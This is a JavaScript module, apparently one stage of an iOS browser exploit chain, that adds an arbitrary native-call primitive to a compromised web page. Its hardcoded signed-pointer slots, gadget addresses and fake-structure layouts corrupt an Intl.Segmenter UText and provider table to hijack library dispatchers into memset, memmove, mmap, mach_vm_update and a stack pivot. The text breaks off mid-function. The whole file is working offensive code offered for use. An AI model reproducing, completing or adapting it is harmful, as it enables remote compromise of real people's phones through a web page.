/* x05_final.js -- reusable x0-x5 call helper for the RESEARCH.md §1.2.3 chain.
 *
 * Static/repo module for the held Air page (24A437 / iOS 27.0).  It stages the
 * byte-confirmed two-call composition:
 *
 *   site N (_utext_next32) -> invoke (bit1=1, bit2=1)
 *     dispatch 1: libwebrtc x4/x5 setter (slot 0x2d2905c68 -> 0x2b7006e68)
 *     dispatch 2: MediaToolbox dispatcher (slot 0x1ea8d4158 -> 0x196ff905c)
 *                 -> chosen signed target
 *
 * At the target entry the register file is:
 *   x0 = [P+0x40]          caller-chosen
 *   x1 = [P+0x38]          the PAC-signed callee qword (NOT caller-chosen)
 *   x2 = [X9+0x20]         caller-chosen
 *   x3 = [X9+0x28]         caller-chosen
 *   x4 = [X8+0x30]         caller-chosen
 *   x5 = [X9+0x30]         caller-chosen
 *   x6/x7                  inherited (uncontrolled here)
 *
 * Chunk layout (h = butterfly of a fresh 1024-double C array, 0x2000 bytes):
 *   P=0x700  B=0x780  Q=0x800  X8=0x1800  X9=0x1900  CNT=0x1a00  RBUF=0x1b00
 *   SCRATCH=0x1c00..0x1fff (0x400 bytes)  P3=0x680 (capture mode only)
 *
 * All gates are read-only and fail closed before any chunk/UText write or
 * call.  The helper allocates fresh C/T2 arrays and a fresh Segmenter iterator
 * per call (same shape as mapPage/mpRec3): no page C/T2/FY state is clobbered.
 * It never writes shared-cache/TPRO/permanent pages; targets are restricted to
 * the gated signed slots or explicit caller-supplied gates.
 *
 * Usage on the held page (after nc-native.js has mounted window.sys):
 *   var r = window.sys.callX05("memset",
 *       { x0: "h+0x1c00", x2: 0x20 },
 *       { readback: [{ addr: "h+0x1c00", len: 0x20 }] });
 *   // or window.__ncX05({ slot: 0x1e9c0cc88n, target: 0x18c377940n }, args)
 *   // or window.__ncX05.gates(); window.__ncX05.selfTest({stage:"memset"});
 *
 * Module exports for Node tests: { makeApi, ADDR, LAYOUT, MASK, VERSION }.
 * Browser: defines window.__ncX05 (callable) and attaches sys.callX05 if
 * window.sys exists; call __ncX05.attach(window.sys) after a late mount.
 */
(function (root, factory) {
  "use strict";
  var mod = factory(root);
  var api = mod.makeApi(root);
  if (typeof module !== "undefined" && module.exports) {
    module.exports = mod;
    module.exports.api = api;
  }
  if (root && typeof root === "object" && root.window === root) {
    try {
      root.__ncX05 = api;
      root.__ncX05Install = function (sysObj) {
        return api.attach(sysObj || root.sys || root.NCSYS);
      };
      api.attach(root.sys || root.NCSYS);
    } catch (e0) {}
  }
})(typeof globalThis !== "undefined" ? globalThis : this, function (root) {
  "use strict";

  var VERSION = "1.0";
  var MASK = 0x7fffffffffn;          /* 39-bit arm64e user VA (prims.py:134) */
  var MAGIC = 0x345ad82cn;           /* UText magic */
  var U18 = 0x1000000000000n;
  var U28 = 0x8000000100000000n;
  var U70 = 1n;
  var FILL = 0x61002000210061n;      /* safe non-surrogate UChar fill */
  var XS = "a! ";

  /* Chunk layout, section 5 of RESEARCH.md + scratch/P3 extension. */
  var LAYOUT = {
    CHUNK: 0x2000, P3: 0x680, P: 0x700, B: 0x780, Q: 0x800,
    X8: 0x1800, X9: 0x1900, CNT: 0x1a00, RBUF: 0x1b00,
    SCRATCH: 0x1c00, SCRATCH_LEN: 0x400,
    CTRL_BITS: 6n                  /* bit1 (x0=P+0x18) | bit2 (dispatch 2) */
  };

  /* 24A437 byte-confirmed slots/targets and build-independent code qwords.
     (RESEARCH.md, RESEARCH.md,
      RESEARCH.md live gates.) */
  var ADDR = {
    invoke: {
      name: "invoke", conf: "CONFIRMED",
      slot: 0x1ebecba28n, target: 0x1abde7cd8n,
      gates: [[0n, 0xa9bd57f6d503237fn]]
    },
    setter: {
      name: "setter", conf: "CONFIRMED",
      slot: 0x2d2905c68n, target: 0x2b7006e68n,
      gates: [[0n, 0xf9400429f9400408n], [0x2cn, 0xa9432525a9432104n]],
      copies: [
        { slot: 0x2d2905c68n, target: 0x2b7006e68n },
        { slot: 0x2d2905dc0n, target: 0x2b7008300n },
        { slot: 0x2d2905f18n, target: 0x2b7009764n }
      ]
    },
    dispatcher: {
      name: "dispatcher", conf: "CONFIRMED",
      slot: 0x1ea8d4158n, target: 0x196ff905cn,
      gates: [[0n, 0xb4000061f9401001n], [8n, 0xd61f083ff9401400n]]
    },
    memset: {
      name: "memset", conf: "CONFIRMED",
      slot: 0x1e9c0cc88n, target: 0x18c377940n,
      gates: [[0n, 0xb200c3e392401c21n], [8n, 0x4e080c209b037c21n]]
    },
    memmove: {
      name: "memmove", conf: "CONFIRMED",
      slot: 0x1e9c0cc78n, target: 0x18c377fa0n,
      gates: [[0n, 0xeb02007fcb010003n], [8n, 0xaa0003e354000e43n]]
    },
    mach_vm_update: {
      name: "mach_vm_update", conf: "CONFIRMED",
      slot: 0x271c334d8n, target: 0x237f16fb0n,
      gates: [[0n, 0x7103fc1f14002715n]],
      extra: [{ addr: 0x237f20c04n, q: 0xa9bb6ffcd503237fn }]
    },
    mmap: {
      name: "mmap", conf: "CONFIRMED",
      slot: 0x1e84fc4b8n, target: 0x237efdd8cn,
      gates: [[0n, 0xa9bd57f6d503237fn], [0x14n, 0xaa0303f4aa0403f5n]]
    },
    getgid: {
      name: "getgid", conf: "CONFIRMED",
      slot: 0x271421dc0n, target: 0x237f0431cn,
      gates: [[0n, 0xd4001001d28005f0n]]
    },
    pivot: {
      name: "pivot", conf: "CONFIRMED",
      slot: 0x1eb3a9308n, target: 0x1a353425cn,
      gates: [[0n, 0xd61f087fa9400003n]]
    },
    retcap: {
      name: "retcap", conf: "CONFIRMED",
      slot: 0x1ef1affa8n, target: 0x1d2b7ed30n,
      gates: [
        [0n, 0xa9be4ff4d503237fn], [8n, 0x910043fda9017bfdn],
        [0x10n, 0xf9400808aa0003f3n], [0x18n, 0xf9001260d63f091fn],
        [0x20n, 0xa8c24ff4a9417bfdn]
      ],
      tail: { at: 0x28n, mask: 0xffffffffn, q: 0xd65f0fffn }
    }
  };

  var NAMES = {
    "invoke": "invoke", "setter": "setter", "libwebrtc-setter": "setter",
    "dispatcher": "dispatcher", "disp": "dispatcher",
    "memset": "memset", "__platform_memset": "memset",
    "memmove": "memmove", "__platform_memmove": "memmove",
    "mach_vm_update": "mach_vm_update", "mach-vm-update": "mach_vm_update",
    "_mach_vm_update": "mach_vm_update",
    "_mach_vm_update_pointers_with_remote_tags": "mach_vm_update",
    "mach_vm_update_pointers_with_remote_tags": "mach_vm_update",
    "mmap": "mmap", "_mmap": "mmap",
    "getgid": "getgid", "_getgid": "getgid",
    "pivot": "pivot", "retcap": "retcap"
  };

  function hx(v) {
    if (v === null || v === undefined) return null;
    try { return "0x" + BigInt(v).toString(16); }
    catch (e) { return String(v); }
  }
  function pad2(n) {
    var s = (n & 0xff).toString(16);
    return s.length < 2 ? "0" + s : s;
  }
  function big(v) {
    if (v === null || v === undefined) return null;
    try {
      if (typeof v === "bigint") return v;
      if (typeof v === "number") {
        if (!isFinite(v) || Math.floor(v) !== v || v < 0 ||
            !Number.isSafeInteger(v)) return null;
        return BigInt(v);
      }
      if (typeof v === "string") {
        var s = v.trim();
        if (/^0x[0-9a-f]+$/i.test(s)) return BigInt(s);
        if (/^\d+$/.test(s)) return BigInt(s);
      }
    } catch (e) {}
    return null;
  }
  function coerce64(v) {
    var b = big(v);
    if (b === null || b < 0n || b > 0xffffffffffffffffn) return null;
    return b;
  }
  function isNaNPattern(v) {
    return (v & 0x7ff0000000000000n) === 0x7ff0000000000000n &&
           (v & 0x000fffffffffffffn) !== 0n;
  }

  function gateFromString(v) {
    var s = String(v || "").trim();
    return NAMES[s.toLowerCase()] || null;
  }

  function findKnownSlot(slotB) {
    var keys = Object.keys(ADDR);
    for (var i = 0; i < keys.length; i++) {
      var k = keys[i], s = ADDR[k];
      if (s.slot === slotB) return { key: k, spec: s, copy: null };
      if (s.copies) {
        for (var j = 0; j < s.copies.length; j++)
          if (s.copies[j].slot === slotB)
            return { key: k, spec: s, copy: s.copies[j] };
      }
    }
    return null;
  }

  /* Byte-safe out-of-window fallback reader: copy qwords with the gated
     sys.memmove into a scratch Uint8Array.  read64Any/__rr can return null
     for code addresses at 4-mod-8 targets (or with an unusable preceding
     IndexingHeader), which blocked the live x05 gates; sys.memmove after the
     chunkNativeStart=0 fix reads any mapped address into a DataView scratch
     buffer.  Returns null when sys.memmove is absent/refused or addrof / the
     scratch cell read fails (gates then fail closed as before). */
  function makeMemRead(win, R, A) {
    try {
      var sys = win.sys || win.NCSYS;
      if (!sys || typeof sys.memmove !== "function") return null;
      if (typeof R !== "function" || typeof A !== "function") return null;
      var buf = new ArrayBuffer(0x80), u8 = new Uint8Array(buf), dv = new DataView(buf);
      var cell = A(u8);
      if (cell == null) return null;
      var vec = R(BigInt(cell) + 0x10n);
      if (vec == null) return null;
      var da = BigInt(vec) & 0x00ffffffffffffffn;
      if (!da || (da & 7n) !== 0n) return null;
      var HDR = 0x2000000020000000n;
      dv.setBigUint64(0, HDR, true);
      dv.setBigUint64(0x40, HDR, true);
      var dst = da + 8n;
      return function (a) {
        try {
          a = BigInt(a);
          var base = a & ~7n, off = a - base;
          var n = (off === 0n) ? 8 : 16;
          var r = sys.memmove(dst, base, n);
          if (!r || r.ok !== true) return null;
          var lo = dv.getBigUint64(8, true);
          if (off === 0n) return lo;
          var hi = dv.getBigUint64(16, true);
          var sh = off * 8n;
          return ((lo >> sh) | (hi << (64n - sh))) & 0xffffffffffffffffn;
        } catch (e) { return null; }
      };
    } catch (e2) { return null; }
  }

  function envOf(win) {
    try {
      if (!win) return { e: "no-window" };
      var pg = win.__pg;
      if (!pg || pg.g !== 1) return { e: "no-pg" };
      var R = win.__rr || win.read64Any;
      var A = win.addrof;
      var X = win.NCX;
      if (typeof R !== "function" || typeof A !== "function" || !X)
        return { e: "noprim" };
      if (typeof X.V !== "function" || typeof X.f !== "function" ||
          typeof X.bits !== "function" || typeof X.mk !== "function")
        return { e: "noncx" };
      var S;
      try { S = BigInt(pg.S); } catch (e1) { return { e: "slide" }; }
      if (S < 0n || S >= 0x20000000n || (S & 0x3fffn) !== 0n)
        return { e: "slide", S: hx(S) };
      if (pg.pf == null) return { e: "pf" };
      var pf;
      try { pf = BigInt(pg.pf); } catch (e2) { return { e: "pf" }; }
      return { win: win, pg: pg, R: R, A: A, X: X, V: X.V, f: X.f,
               bits: X.bits, mk: X.mk, S: S, pf: pf,
               memRead: makeMemRead(win, R, A) };
    } catch (e3) {
      return { e: "env", m: String(e3 && e3.message || e3).slice(0, 120) };
    }
  }

  function rd(env, a) {
    try {
      var v = env.R(a);
      if (v !== null && v !== undefined) return v;
    } catch (e) {}
    try {
      if (typeof env.memRead === "function") return env.memRead(a);
    } catch (e2) {}
    return null;
  }

  /* ---- read-only gates -------------------------------------------------- */
  function gateOne(env, spec, slotB, targetB, gates, extra, tail, qwordB, opts) {
    var S = env.S;
    var g = {
      name: spec && spec.name ? spec.name : "target",
      conf: spec && spec.conf ? spec.conf : "CUSTOM",
      slot: slotB === null || slotB === undefined ? null : hx(slotB),
      live: slotB === null || slotB === undefined ? null : hx(slotB + S),
      target: hx(targetB), want: hx(targetB + S),
      qword: null, masked: null, gates: [], extra: [], ok: false, why: null
    };
    if (!targetB || targetB < 0x180000000n || targetB >= 0x4000000000n ||
        (targetB & 3n) !== 0n) {
      g.why = "target-range";
      return g;
    }
    var q;
    if (slotB !== null && slotB !== undefined) {
      q = rd(env, slotB + S);
      g.qword = hx(q);
      if (q === null || q === undefined || q === 0n) {
        g.why = "no-qword";
        return g;
      }
      g.masked = hx(q & MASK);
      if ((q & MASK) !== targetB + S) {
        g.why = "masked-mismatch";
        g.delta = hx((q & MASK) - (targetB + S));
        return g;
      }
      if (qwordB !== null && qwordB !== undefined &&
          (qwordB & MASK) !== targetB + S) {
        g.why = "qword-mismatch";
        return g;
      }
    } else {
      q = qwordB;
      if (q === null || q === undefined || q === 0n) {
        g.why = "no-qword";
        return g;
      }
      g.qword = hx(q);
      g.masked = hx(q & MASK);
      if ((q & MASK) !== targetB + S) {
        g.why = "masked-mismatch";
        g.delta = hx((q & MASK) - (targetB + S));
        return g;
      }
    }
    var live = targetB + S;
    if (!gates || !gates.length) {
      if (!(opts && opts.allowUncheckedCode === true)) {
        g.why = "no-code-gate";
        return g;
      }
      if (rd(env, live) === null) {
        g.why = "unreadable-code";
        return g;
      }
    } else {
      for (var i = 0; i < gates.length; i++) {
        var off = gates[i][0], want = gates[i][1];
        var got = rd(env, live + off);
        g.gates.push({ at: hx(off), want: hx(want), got: hx(got) });
        if (got !== want) {
          g.why = "shape@" + hx(off);
          return g;
        }
      }
    }
    if (extra && extra.length) {
      for (var j = 0; j < extra.length; j++) {
        var ea = extra[j].addr + S;
        var eq = rd(env, ea);
        g.extra.push({ addr: hx(extra[j].addr), live: hx(ea),
                       want: hx(extra[j].q), got: hx(eq) });
        if (eq !== extra[j].q) {
          g.why = "extra@" + hx(extra[j].addr);
          return g;
        }
      }
    }
    if (tail) {
      var tq = rd(env, live + tail.at);
      g.tail = { at: hx(tail.at), mask: hx(tail.mask),
                 want: hx(tail.q), got: hx(tq) };
      if (tq === null || tq === undefined || (tq & tail.mask) !== tail.q) {
        g.why = "tail";
        return g;
      }
    }
    g.ok = true;
    return g;
  }

  function gateSpec(env, key, opts) {
    var spec = ADDR[key];
    var g = gateOne(env, spec, spec.slot, spec.target, spec.gates,
                    spec.extra, spec.tail, null, opts);
    if (spec.copies) {
      var copies = [], all = true;
      for (var i = 0; i < spec.copies.length; i++) {
        var c = spec.copies[i];
        var cg = gateOne(env, { name: spec.name + "[" + i + "]",
                                conf: spec.conf },
                         c.slot, c.target, spec.gates, spec.extra,
                         spec.tail, null, opts);
        copies.push(cg);
        if (!cg.ok) all = false;
      }
      g.copies = copies;
      g.copiesOk = all;
      if (g.ok && !all) {
        g.ok = false;
        g.why = "setter-copy-gate";
      }
    }
    return g;
  }

  function gatesOf(env, names, opts) {
    var out = { ok: true, build: "24A437", S: hx(env.S),
                mask: hx(MASK), gates: {} };
    if (!names || !names.length) {
      names = ["invoke", "setter", "dispatcher", "memset", "memmove",
               "mach_vm_update", "mmap", "getgid", "pivot", "retcap"];
    }
    for (var i = 0; i < names.length; i++) {
      var k = names[i];
      var g = gateSpec(env, k, opts);
      out.gates[k] = g;
      if (!g.ok) out.ok = false;
    }
    return out;
  }

  /* ---- target resolution ------------------------------------------------ */
  function normGates(gs) {
    if (!Array.isArray(gs)) return null;
    var out = [];
    for (var i = 0; i < gs.length; i++) {
      var e = gs[i];
      if (!e || e.length < 2) return null;
      var off = coerce64(e[0]), q = coerce64(e[1]);
      if (off === null || q === null) return null;
      out.push([off, q]);
    }
    return out;
  }
  function normExtra(ex) {
    if (ex == null) return null;
    if (!Array.isArray(ex)) return null;
    var out = [];
    for (var i = 0; i < ex.length; i++) {
      var e = ex[i];
      if (!e) return null;
      var a = coerce64(e.addr != null ? e.addr : e.a);
      var q = coerce64(e.q != null ? e.q : e.want);
      if (a === null || q === null) return null;
      out.push({ addr: a, q: q });
    }
    return out;
  }
  function normTail(t) {
    if (t == null) return null;
    if (typeof t !== "object") return null;
    var at = coerce64(t.at), mask = coerce64(t.mask), q = coerce64(t.q);
    if (at === null || mask === null || q === null) return null;
    return { at: at, mask: mask, q: q };
  }

  function resolveTarget(env, target, opts) {
    var S = env.S, MASKV = MASK;
    opts = opts || {};
    var t = target, gates, extra, tail, tgtB, slotB, qwB, name, spec = null;

    if (typeof t === "string" && gateFromString(t)) {
      var key = gateFromString(t);
      var sp = ADDR[key];
      var g = gateSpec(env, key, opts);
      return { ok: g.ok, gate: g, qwordB: g.qword == null ? null : BigInt(g.qword),
               targetB: sp.target, slotB: sp.slot, name: sp.name, spec: sp };
    }

    if (typeof t === "object" && t !== null) {
      slotB = t.slot != null ? coerce64(t.slot) : null;
      qwB = t.qword != null ? coerce64(t.qword) : null;
      tgtB = t.target != null ? coerce64(t.target) : null;
      if (t.slot != null && slotB === null) return { e: "target-slot" };
      if (t.qword != null && qwB === null) return { e: "target-qword" };
      if (t.target != null && tgtB === null) return { e: "target" };
      var known = slotB !== null ? findKnownSlot(slotB) : null;
      if (!known && t.name && gateFromString(String(t.name))) {
        var nk = gateFromString(String(t.name));
        var ns = ADDR[nk];
        if (slotB === null && tgtB === null && qwB === null) {
          var ng = gateSpec(env, nk, opts);
          return { ok: ng.ok, gate: ng,
                   qwordB: ng.qword == null ? null : BigInt(ng.qword),
                   targetB: ns.target, slotB: ns.slot, name: ns.name,
                   spec: ns };
        }
      }
      if (known) {
        spec = known.spec;
        if (tgtB === null)
          tgtB = known.copy ? known.copy.target : spec.target;
        if (t.gates == null) gates = spec.gates;
        else gates = normGates(t.gates);
        if (t.extra == null) extra = spec.extra || null;
        else { extra = normExtra(t.extra); if (t.extra != null && extra === null) return { e: "extra" }; }
        if (t.tail == null) tail = spec.tail || null;
        else { tail = normTail(t.tail); if (t.tail != null && tail === null) return { e: "tail" }; }
        name = t.name || spec.name;
      } else {
        gates = t.gates != null ? normGates(t.gates) : [];
        if (t.gates != null && gates === null) return { e: "gates" };
        extra = t.extra != null ? normExtra(t.extra) : null;
        if (t.extra != null && extra === null) return { e: "extra" };
        tail = t.tail != null ? normTail(t.tail) : null;
        if (t.tail != null && tail === null) return { e: "tail" };
        name = t.name || "custom";
      }
      if (slotB !== null) {
        if (tgtB === null) {
          var qlive = rd(env, slotB + S);
          if (qlive != null && (qlive & MASKV) >= S)
            tgtB = (qlive & MASKV) - S;
        }
        if (tgtB === null) return { e: "target" };
        if (!gates || !gates.length) {
          if (!(opts && opts.allowUncheckedCode === true)) {
            if (!known) return { e: "no-code-gate" };
            gates = known.spec.gates;
          }
        }
        var g1 = gateOne(env, spec || { name: name }, slotB, tgtB,
                         gates, extra, tail, qwB, opts);
        return { ok: g1.ok, gate: g1,
                 qwordB: rd(env, slotB + S), targetB: tgtB,
                 slotB: slotB, name: name,
                 spec: spec || { name: name } };
      }
      if (qwB !== null) {
        if (tgtB === null) {
          var m = qwB & MASKV;
          var foundSpec = null;
          var ks = Object.keys(ADDR);
          for (var ki = 0; ki < ks.length; ki++) {
            if (ADDR[ks[ki]].target + S === m) {
              foundSpec = ADDR[ks[ki]]; break;
            }
          }
          if (foundSpec) {
            spec = foundSpec;
            tgtB = foundSpec.target;
            if (t.gates == null) gates = foundSpec.gates;
            if (t.extra == null) extra = foundSpec.extra || null;
            if (t.tail == null) tail = foundSpec.tail || null;
            name = t.name || foundSpec.name;
          } else if (m >= S) {
            tgtB = m - S;
          }
        }
        if (tgtB === null) return { e: "target" };
        if (!gates || !gates.length) {
          if (!(opts && opts.allowUncheckedCode === true)) {
            if (spec) gates = spec.gates;
            else return { e: "no-code-gate" };
          }
        }
        var g2 = gateOne(env, spec || { name: name }, null, tgtB,
                         gates || [], extra, tail, qwB, opts);
        return { ok: g2.ok, gate: g2,
                 qwordB: qwB, targetB: tgtB,
                 slotB: null, name: name,
                 spec: spec || { name: name } };
      }
      return { e: "target" };
    }

    /* number / bigint / numeric string: slot address below 2^63, else qword */
    var b = big(t);
    if (b === null) return { e: "target" };
    if (b >= 0x8000000000000000n)
      return resolveTarget(env, { qword: b }, opts);
    var knownSlot = findKnownSlot(b);
    if (knownSlot) {
      var sg = gateSpec(env, knownSlot.key, opts);
      var st = knownSlot.copy ? knownSlot.copy.target :
               ADDR[knownSlot.key].target;
      return { ok: sg.ok, gate: sg,
               qwordB: sg.qword == null ? null : BigInt(sg.qword),
               targetB: st, slotB: b, name: knownSlot.spec.name,
               spec: knownSlot.spec };
    }
    if (opts.target != null) {
      var ot = coerce64(opts.target);
      if (ot === null) return { e: "target" };
      var og = opts.gates != null ? normGates(opts.gates) : [];
      if (opts.gates != null && og === null) return { e: "gates" };
      if (!og || !og.length) {
        if (!(opts && opts.allowUncheckedCode === true))
          return { e: "no-code-gate" };
        og = [];
      }
      var oe = opts.extra != null ? normExtra(opts.extra) : null;
      if (opts.extra != null && oe === null) return { e: "extra" };
      var otail = opts.tail != null ? normTail(opts.tail) : null;
      if (opts.tail != null && otail === null) return { e: "tail" };
      var g3 = gateOne(env, { name: "custom" }, b, ot, og, oe, otail, null, opts);
      return { ok: g3.ok, gate: g3, qwordB: rd(env, b + S),
               targetB: ot, slotB: b, name: "custom",
               spec: { name: "custom" } };
    }
    return { e: "unknown-slot",
             note: "slot not in the 24A437 table; pass opts.target+opts.gates" };
  }

  /* ---- value resolution / chunk writing --------------------------------- */
  function resolveValue(v, h) {
    if (v === null || v === undefined) return 0n;
    if (typeof v === "object" && v.chunkOff !== undefined) {
      var off = coerce64(v.chunkOff);
      if (off === null || off + 8n > BigInt(LAYOUT.CHUNK)) return null;
      return h + off;
    }
    if (typeof v === "string") {
      var s = v.trim();
      var m = /^h\+(0x[0-9a-f]+|\d+)$/i.exec(s);
      if (m) {
        var o = BigInt(m[1]);
        if (o < 0n || o + 8n > BigInt(LAYOUT.CHUNK)) return null;
        return h + o;
      }
    }
    return coerce64(v);
  }

  function readBack(env, h, list) {
    if (list == null) return null;
    var arr = Array.isArray(list) ? list : [list];
    var out = [];
    for (var i = 0; i < arr.length; i++) {
      var e = arr[i];
      var addr = (e && typeof e === "object" && e.addr !== undefined) ? e.addr : e;
      var len = (e && typeof e === "object" && e.len != null) ? Number(e.len) : 8;
      if (!(len >= 1 && len <= 0x400)) {
        out.push({ e: "len", len: len }); continue;
      }
      var a = resolveValue(addr, h);
      if (a === null) { out.push({ e: "addr" }); continue; }
      var bytes = [], bad = false, base = a & ~7n, sh = a & 7n;
      var need = Number(sh) + len;
      for (var q = 0; q < Math.ceil(need / 8); q++) {
        var w = rd(env, base + 8n * BigInt(q));
        if (w === null || w === undefined) { bad = true; break; }
        for (var j = 0; j < 8; j++)
          bytes.push(Number((w >> BigInt(8 * j)) & 0xffn));
      }
      if (bad) { out.push({ addr: hx(a), len: len, e: "unreadable" }); continue; }
      var sl = bytes.slice(Number(sh), Number(sh) + len);
      var hex = "";
      for (var k = 0; k < sl.length; k++) hex += pad2(sl[k]);
      out.push({ addr: hx(a), len: len, hex: hex,
                 qwords: sl.length >= 8 ? hx(
                   BigInt("0x" + sl.slice(0, 8).reverse().map(pad2).join(""))) : null });
    }
    return out;
  }

  /* ---- public factory --------------------------------------------------- */
  function makeApi(win) {
    win = win || root;

    function fail(e, extra) {
      var o = { ok: false, e: e };
      if (extra) for (var k in extra) if (extra[k] !== undefined) o[k] = extra[k];
      return o;
    }

    function gates(opts) {
      try {
        var env = envOf(win);
        if (env.e) return fail(env.e, env);
        var out = gatesOf(env, null, opts || {});
        var keys = Object.keys(out.gates), report = {};
        for (var i = 0; i < keys.length; i++) report[keys[i]] = out.gates[keys[i]];
        out.gates = report;
        out.allow = {};
        for (var k in ADDR) out.allow[k] = hx(ADDR[k].slot);
        out.controlled = ["x0", "x2", "x3", "x4", "x5"];
        out.limitation = "x1 at a dispatcher target is the signed callee qword";
        return out;
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }

    function call(target, args, opts) {
      try {
        opts = opts || {};
        args = args || {};
        var env = envOf(win);
        if (env.e) return fail(env.e, env);
        var capture = opts.capture === true || opts.retcap === true;

        var rt = resolveTarget(env, target, opts);
        if (rt.e) return fail(rt.e, rt);
        if (!rt.ok) return fail("gate", { target: rt.gate });

        /* gate every used callee before any write/call */
        var needed = ["invoke", "setter", "dispatcher"];
        if (capture) needed = ["invoke", "setter", "dispatcher", "pivot", "retcap"];
        var G = gatesOf(env, needed, opts);
        if (!G.ok) return fail("gate", { gates: G });
        if (!rt.gate || !rt.gate.ok)
          return fail("gate", { target: rt.gate, gates: G });

        if (args.x1 !== undefined && args.x1 !== null)
          return fail("x1", { note: "x1 at the target is the signed callee qword; not caller-controlled" });

        var invokeQ = BigInt(G.gates.invoke.qword);
        var setterQ = BigInt(G.gates.setter.qword);
        var dispQ = BigInt(G.gates.dispatcher.qword);
        var calleeQ = rt.qwordB;
        if (calleeQ === null || calleeQ === undefined || calleeQ === 0n)
          return fail("target-qword");
        var pivotQ = capture ? BigInt(G.gates.pivot.qword) : null;
        var retcapQ = capture ? BigInt(G.gates.retcap.qword) : null;

        var C = env.mk(1024), T2 = env.mk(24);
        var h = rd(env, env.A(C) + 8n);
        var Tb = rd(env, env.A(T2) + 8n);
        if (h === null || h === undefined || Tb === null || Tb === undefined ||
            (h & 7n) !== 0n || (Tb & 7n) !== 0n)
          return fail("chunk");

        var x0 = resolveValue(args.x0, h);
        var x2 = resolveValue(args.x2, h);
        var x3 = resolveValue(args.x3, h);
        var x4 = resolveValue(args.x4, h);
        var x5 = resolveValue(args.x5, h);
        var vals = { x0: x0, x2: x2, x3: x3, x4: x4, x5: x5 };
        var names = ["x0", "x2", "x3", "x4", "x5"];
        for (var vi = 0; vi < names.length; vi++) {
          var vv = vals[names[vi]];
          if (vv === null || vv === undefined)
            return fail("arg", { reg: names[vi] });
          if (vv < 0n || vv > 0xffffffffffffffffn || isNaNPattern(vv))
            return fail("arg-nan", { reg: names[vi], value: hx(vv) });
        }

        var P = h + BigInt(LAYOUT.P), B = h + BigInt(LAYOUT.B),
            Q = h + BigInt(LAYOUT.Q), X8 = h + BigInt(LAYOUT.X8),
            X9 = h + BigInt(LAYOUT.X9), CNT = h + BigInt(LAYOUT.CNT),
            RBUF = h + BigInt(LAYOUT.RBUF),
            SCR = h + BigInt(LAYOUT.SCRATCH),
            P3 = h + BigInt(LAYOUT.P3);

        /* fresh chunk, same fill as the proven mpRec3 shape */
        C.fill(env.f(FILL));
        var cellErr = null;
        function setCell(off, val) {
          var i = Number(BigInt(off) / 8n);
          if (!Number.isInteger(i) || i < 0 || i >= 1024) {
            cellErr = { i: i }; return;
          }
          C[i] = env.f(val);
          if (env.bits(C[i]) !== val) { cellErr = { i: i, e: "bits" }; return; }
          var got = rd(env, h + BigInt(off));
          if (got !== val) { cellErr = { i: i, e: "mem", got: hx(got) }; return; }
        }

        /* invoke struct P */
        setCell(0x700n, Q);                 /* [P]      = x1 at dispatch 1 */
        setCell(0x708n, 0n);                /* [P+8]    = x2 at dispatch 1 */
        setCell(0x710n, 0n);                /* [P+0x10] = x3 at dispatch 1 */
        setCell(0x718n, 0n);                /* [P+0x18] loaded as x9; bit1=1 ignores it */
        setCell(0x720n, X8 - 0x1024n);      /* [P+0x20] setter [x0+8] */
        setCell(0x728n, 0n);                /* [P+0x28] unused with bit1=1 */
        setCell(0x730n, B | LAYOUT.CTRL_BITS); /* [P+0x30] control B|6 */
        setCell(0x738n, calleeQ);           /* [P+0x38] dispatcher callee / target x1 */
        setCell(0x740n, x0);                /* [P+0x40] target x0 */
        /* dispatch callee block B */
        setCell(0x780n, setterQ);           /* [B]      = dispatch 1 */
        setCell(0x788n, 0n);                /* [B+8] */
        setCell(0x790n, dispQ);             /* [B+0x10] = dispatch 2 */
        /* setter second struct Q */
        setCell(0x800n, 0n);                /* [Q] */
        setCell(0x808n, X9 - 0x1024n);      /* [Q+8] */
        /* setter X8 compare cells + x4 */
        setCell(0x1800n, 0n); setCell(0x1808n, 0n);
        setCell(0x1810n, 0n); setCell(0x1818n, 0n);
        setCell(0x1820n, 0n); setCell(0x1828n, 0n); /* x0/x1 compare */
        setCell(0x1830n, x4);               /* [X8+0x30] -> x4 */
        setCell(0x1838n, 0n);
        /* setter X9 compare cells + x2/x3/x5 */
        setCell(0x1900n, 0n); setCell(0x1908n, 0n);
        setCell(0x1910n, 0n); setCell(0x1918n, 0n);
        setCell(0x1920n, x2);               /* [X9+0x20] -> x2 */
        setCell(0x1928n, x3);               /* [X9+0x28] -> x3 */
        setCell(0x1930n, x5);               /* [X9+0x30] -> x5 */
        setCell(0x1938n, 0n);
        /* count cell + reply buffer readable/writable zero */
        setCell(0x1a00n, 0n);
        for (var rbi = 0; rbi < 32; rbi++)
          setCell(0x1b00n + 8n * BigInt(rbi), 0n);
        if (capture) {
          setCell(0x680n, 0n);
          setCell(0x688n, 0n);
          setCell(0x690n, invokeQ);         /* [P3+0x10] retcap callee */
          setCell(0x698n, 0n);
          setCell(0x6a0n, 0n);              /* [P3+0x20] captured return */
        }
        if (cellErr) return fail("cell", { cell: cellErr });

        /* fresh provider table T2 (Tb): site N callee at index 4 (+0x20) */
        var nl = rd(env, env.pf + 0x18n);
        for (var ti = 0; ti < 14; ti++) {
          var tq = rd(env, env.pf + 8n * BigInt(ti));
          if (!tq) tq = nl;
          if (tq === null || tq === undefined) return fail("tfill", { i: ti });
          T2[ti] = env.f(tq);
          if (rd(env, Tb + 8n * BigInt(ti)) !== env.bits(T2[ti]))
            return fail("tfill", { i: ti });
        }
        var providerQ = capture ? pivotQ : invokeQ;
        T2[4] = env.f(providerQ);
        if (rd(env, Tb + 0x20n) !== providerQ) return fail("tb");

        /* fresh Segmenter iterator -> its embedded UText */
        var XSv = "";
        for (var xsi = 0; xsi < 200; xsi++) XSv += XS;
        var g = new win.Intl.Segmenter("en", { granularity: "sentence" }).segment(XSv);
        var t = g[Symbol.iterator]();
        var u = (rd(env, env.A(t) + 0x10n) || 0n) + 0x88n;
        if ((rd(env, u) & 0xffffffffn) !== MAGIC)
          return fail("magic", { u: hx(u) });

        function putField(a, v) {
          try { env.V(a, v); } catch (e) {}
          return rd(env, a) === v;
        }
        var rp = 1;
        rp = rp && putField(u + 0x18n, U18);
        rp = rp && putField(u + 0x28n, U28);
        rp = rp && putField(u + 0x30n, h);
        rp = rp && putField(u + 0x38n, Tb);
        rp = rp && putField(u + 0x70n, U70);
        if (capture) {
          rp = rp && putField(u + 0x00n, retcapQ);
          rp = rp && putField(u + 0x08n, P3);
        }
        rp = rp && putField(u + 0x10n, P);
        rp = rp && putField(u + 0x20n, 0n);   /* last, as in mpRec3 */
